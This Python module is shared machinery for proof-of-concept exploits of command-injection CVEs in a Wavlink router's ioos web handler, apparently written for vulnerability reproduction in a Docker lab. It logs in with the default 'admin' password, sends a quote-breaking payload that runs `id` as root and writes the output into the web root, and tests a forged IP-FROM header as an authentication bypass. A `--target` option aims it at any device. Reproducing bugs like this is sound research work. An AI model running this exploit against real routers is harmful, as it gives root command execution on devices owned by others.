#!/usr/bin/env python3
"""Shared machinery for the WL-WN530BE1-A ioos command-injection PoCs.

CVE-2026-120198 and CVE-2026-113802 are the same bug in two handlers: a
parameter formatted into a `uci set ...='%s'` string and handed to system().
They differ only in which handler, which parameter and which UCI section, so
everything else -- login, the wire evidence channel, the control matrix, the
verdict -- lives here once.

The evidence rule this module enforces: every verdict is fetched over HTTP from
the target. Nothing is read out of the container. See the docker-vuln-lab skill,
"The verdict comes back over the wire, never out of the container".
"""

import hashlib
import json
import os
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

IMAGE = "wavlink:M30BE1_V251117"
CONTAINER = "wavlink-poc"

# etc/config/winstar ships `option Password admin`; the front-end sends
# md5("admin" + password) as usrid.
DEFAULT_PASSWORD = "admin"

# lighttpd's document root from etc/lighttpd/lighttpd.conf. The CGI/API process
# runs as root, so a write here is served back to any client.
WEBROOT = "/etc/lighttpd/www"

# `id` is used rather than `uname`/`echo`: this busybox carries a reduced applet
# set, `id` is present, `uname` wrote an empty file, and a bare `echo` loses its
# argument to the semicolon split that precedes it.
CMD = "id"


def usrid(password=DEFAULT_PASSWORD):
    return hashlib.md5(("admin" + password).encode()).hexdigest()


def http(target, path, params=None, headers=None, timeout=10):
    """One GET. Returns (status, body-bytes, error-string-or-None).

    Standard library only: every other reproducer in this repository imports
    nothing outside it, and a lab that needs pip to run is a lab fewer readers
    will run. A refused connection is returned as an error rather than raised --
    the back-end is a bare HTTP/1.0 server that resets requests it did not
    expect, and that is a measurement, not a crash."""
    url = "http://%s/%s" % (target, path.lstrip("/"))
    if params:
        url += "?" + urllib.parse.urlencode(params)
    req = urllib.request.Request(url)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read(), None
    except urllib.error.HTTPError as exc:
        # A 4xx/5xx is a real answer from the server, not a transport failure.
        return exc.code, exc.read(), None
    except Exception as exc:                                  # noqa: BLE001
        return None, b"", type(exc).__name__


def resolve_port(name, port):
    out = subprocess.run(
        ["docker", "port", name, "%d/tcp" % port],
        capture_output=True, text=True, timeout=15,
    )
    line = out.stdout.strip().splitlines()
    if not line:
        return None
    return "127.0.0.1:%s" % line[0].rsplit(":", 1)[-1]


def resolve_target(explicit):
    """TARGET wins so the PoC can be aimed at a device someone else started,
    which is the case the finding is about."""
    if explicit:
        return explicit
    t = resolve_port(CONTAINER, 80)
    if not t:
        raise SystemExit("no published port for %s; pass TARGET=host:port"
                         % CONTAINER)
    return t


def start_lab():
    """Run the launch contract and wait until the target answers.

    `docker events` is deliberately not used: it streams only events that happen
    after it attaches, and a 5 s healthcheck can fire before the subscriber is
    listening, leaving it blocked on an event already past. Probing the HTTP
    surface is the condition the PoC actually needs."""
    subprocess.run(["docker", "rm", "-f", CONTAINER], capture_output=True,
                   timeout=60)
    subprocess.run(["docker", "run", "-dP", "--name", CONTAINER, IMAGE],
                   check=True, capture_output=True, timeout=120)
    target = resolve_target(None)
    deadline = time.time() + 90
    last = "no attempt"
    while time.time() < deadline:
        st, _, err = http(target, "/", timeout=3)
        if err is None and st < 500:
            return target
        last = err or "HTTP %d" % st
        time.sleep(0.5)
    raise SystemExit("lab did not serve an HTTP root within 90s (last: %s)" % last)


def login(target, password=DEFAULT_PASSWORD, timeout=10):
    st, raw, err = http(target, "protocol.csp",
                        params={"fname": "system", "opt": "login",
                                "function": "set", "usrid": usrid(password)},
                        timeout=timeout)
    if err:
        raise RuntimeError("login transport error: %s" % err)
    body = json.loads(raw.decode("utf-8", "replace"))
    if body.get("error") != 0:
        raise RuntimeError("login failed: %r" % body)
    return body["token"]


def inject(target, opt, payload, token=None, ip_from=None, timeout=10):
    headers = {"IP-FROM": ip_from} if ip_from is not None else {}
    params = {"opt": opt, "function": "set", "action": "add",
              "group_name": payload, "group_id": "1337"}
    if token:
        params["token"] = token
    st, raw, err = http(target, "protocol.csp", params=params,
                        headers=headers, timeout=timeout)
    if err:
        return None, "(no response: %s)" % err
    text = raw.decode("utf-8", "replace")
    try:
        return st, json.loads(text)
    except ValueError:
        return st, text[:300]


def build_payload(marker):
    """Close ioos's quote, run the command, publish its output where the target
    serves it, reopen a quote so the surrounding `uci set` does not error before
    the shell reaches our command."""
    return "';%s>%s/%s.txt;'" % (CMD, WEBROOT, marker)


def fetch(target, path, timeout=10):
    st, raw, err = http(target, path, timeout=timeout)
    if err:
        return None, ""
    return st, raw.decode("utf-8", "replace")


def cmd_ran(target, marker):
    """True when the target served the command's own output back over HTTP.

    A 200 alone is not enough -- the redirect creates the file even if the
    command failed -- so require the uid line the command itself printed."""
    status, body = fetch(target, "%s.txt" % marker)
    if status is None:
        return False, "(no HTTP response)"
    if status != 200:
        return False, "HTTP %d" % status
    return "uid=" in body, body.strip()


def uniq(tag):
    return "%s-%d" % (tag, int(time.time()))


# --- the three VulDB-disclosed handlers (CVE-2026-140040 / 140041 / 140042) ---
#
# These differ from the two above in the shape of every parameter, so they get
# their own call wrappers rather than being forced through inject(). The sink in
# all three is `mu`, reached over the ioos -> /tmp/ipc_path_mu unix socket; the
# HTTP request only gets ioos to forward the field.

def post(target, opt, params, token=None, timeout=15, headers=None):
    """POST form-encoded to protocol.csp. Returns (status, parsed-body-or-text)."""
    data = dict(params)
    if token:
        data["token"] = token
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(
        "http://%s/protocol.csp?opt=%s" % (target, opt), data=body,
        headers=dict({"Content-Type": "application/x-www-form-urlencoded"},
                     **(headers or {})))
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            raw, status = r.read(), r.status
    except urllib.error.HTTPError as exc:
        raw, status = exc.read(), exc.code
    except Exception as exc:                                  # noqa: BLE001
        return None, type(exc).__name__
    text = raw.decode("utf-8", "replace")
    try:
        return status, json.loads(text)
    except ValueError:
        return status, text[:300]


def get(target, opt, params, token=None, timeout=15):
    q = dict(params)
    if token:
        q["token"] = token
    q.setdefault("fname", "net")
    q.setdefault("opt", opt)
    q.setdefault("function", "get")
    st, raw, err = http(target, "protocol.csp", params=q, timeout=timeout)
    if err:
        return None, err
    text = raw.decode("utf-8", "replace")
    try:
        return st, json.loads(text)
    except ValueError:
        return st, text[:300]


def error_of(body):
    """The `error` field, or a marker that says why there is not one.

    ioos answers `{"error": <n>}` for a request it handled and an HTML page for
    one that never reached the handler, so a missing field is information too."""
    if isinstance(body, dict):
        return body.get("error")
    return "non-json"


def port_forward_rules(target, token):
    st, body = get(target, "port_forward", {"fname": "net"}, token=token)
    if isinstance(body, dict):
        return body.get("rules") or []
    return []


def port_forward_clear(target, token, rounds=6):
    """Delete every rule, re-reading the list between rounds.

    The handler caps the list at 20 and past the cap answers an error that looks
    exactly like a rejected payload -- that cost a wrong turn during the
    reproduction. A single pass over a snapshot is not enough either: a delete
    renumbers the list, so the entries captured before the first delete do not
    all match afterwards. Loop until the list stops shrinking."""
    before = len(port_forward_rules(target, token))
    for _ in range(rounds):
        rules = port_forward_rules(target, token)
        if not rules:
            break
        for r in rules:
            post(target, "port_forward",
                 {"fname": "net", "function": "set", "act": "del",
                  "ip": r.get("ip"), "out_port": r.get("out_port"),
                  "in_port": r.get("in_port"), "proto": r.get("proto"),
                  "name": r.get("name")}, token=token)
        if len(port_forward_rules(target, token)) >= len(rules):
            break
    return before, len(port_forward_rules(target, token))


def alive(target, timeout=6):
    """Is ioos answering? The crash PoC's whole verdict rests on this."""
    st, body = get(target, "mac_filter", {"fname": "net"}, timeout=timeout)
    return st == 200 and isinstance(body, dict)


def run_cases(opt, target, backend, label):
    """The control matrix. D and A must fail, B must fail, C must succeed.

    Naming each case by what it tests, rather than by a letter, is deliberate:
    the letters are only shorthand for the argument the report makes."""
    results = {}

    tag = uniq("d")
    _, body = inject(target, opt, build_payload(tag))
    ok, out = cmd_ran(target, tag)
    results["D  no creds, no header"] = (body, ok, out)

    tag = uniq("a")
    _, body = inject(target, opt, build_payload(tag), ip_from="127.0.0.1")
    ok, out = cmd_ran(target, tag)
    results["A  forged IP-FROM via front-end"] = (body, ok, out)

    tag = uniq("b")
    if backend:
        _, body = inject(backend, opt, build_payload(tag), ip_from="127.0.0.1")
        ok, out = cmd_ran(target, tag)
        results["B  forged IP-FROM direct to :81"] = (body, ok, out)
    else:
        results["B  forged IP-FROM direct to :81"] = (
            "not run (no back-end port)", None, "")

    token = login(target)
    print("[*] token %s" % token)
    tag = uniq("c")
    _, body = inject(target, opt, build_payload(tag), token=token)
    ok, out = cmd_ran(target, tag)
    results["C  authenticated via front-end"] = (body, ok, out)

    return results, token


def run(opt, fmt_string, title):
    """Full PoC entry point shared by both CVE scripts."""
    import argparse

    ap = argparse.ArgumentParser()
    ap.add_argument("--keep", action="store_true", help="leave the container up")
    ap.add_argument("--target", default=os.environ.get("TARGET"),
                    help="host:port of the front-end (80/tcp)")
    ap.add_argument("--backend", default=os.environ.get("BACKEND"),
                    help="host:port of the exposed back-end (81/tcp), case B only")
    args = ap.parse_args()

    own_lab = not args.target
    if own_lab:
        print("[*] starting lab (%s)" % IMAGE)
        target = start_lab()
    else:
        target = resolve_target(args.target)
    backend = args.backend or resolve_port(CONTAINER, 81)
    print("[*] %s" % title)
    print("[*] handler   opt=%s" % opt)
    print("[*] sink      %s" % fmt_string)
    print("[*] front-end %s" % target)
    print("[*] back-end  %s" % (backend or "(not reachable; case B skipped)"))

    results, _ = run_cases(opt, target, backend, title)

    print("\n=== results ===")
    print("%-38s %-9s %-24s %s" % ("case", "executed", "command output", "response"))
    print("-" * 102)
    for k, (body, ok, out) in results.items():
        shown = body if isinstance(body, str) else str(body)
        mark = "n/a" if ok is None else ("YES" if ok else "no")
        print("%-38s %-9s %-24s %s" % (k, mark, out or "-", shown[:32]))

    print("\n=== evidence channel ===")
    print("   every verdict was fetched over HTTP from the target:")
    print("   the payload writes `id` output under %s/ and this script GETs it."
          % WEBROOT)

    a = results["A  forged IP-FROM via front-end"][1]
    b = results["B  forged IP-FROM direct to :81"][1]
    c = results["C  authenticated via front-end"][1]
    d = results["D  no creds, no header"][1]

    print("\n=== verdict ===")
    if c and not d and not a:
        print("%s" % title)
        print("Reproduces as an AUTHENTICATED command injection.")
        print("Root command execution confirmed with valid credentials (case C).")
        print("The forged IP-FROM path does NOT work through the front-end (case A):")
        print("lighttpd's mod_proxy overwrites IP-FROM with the real peer address")
        print("and ioos reads the header the front-end supplies.")
        if b:
            print("Case B executed: a request that reaches ioos without the")
            print("front-end bypasses authentication. That is the simulation")
            print("setup, not something a remote attacker can reach.")
        ok = True
    elif d:
        print("Control failure: the no-credential case executed. The lab is wrong.")
        ok = False
    elif not c:
        print("Authenticated injection did not execute; the lab does not reproduce.")
        ok = False
    else:
        print("Unexpected: the unauthenticated path executed. Re-examine.")
        ok = False

    if own_lab and not args.keep:
        subprocess.run(["docker", "rm", "-f", CONTAINER], capture_output=True,
                       timeout=60)
    return 0 if ok else 1
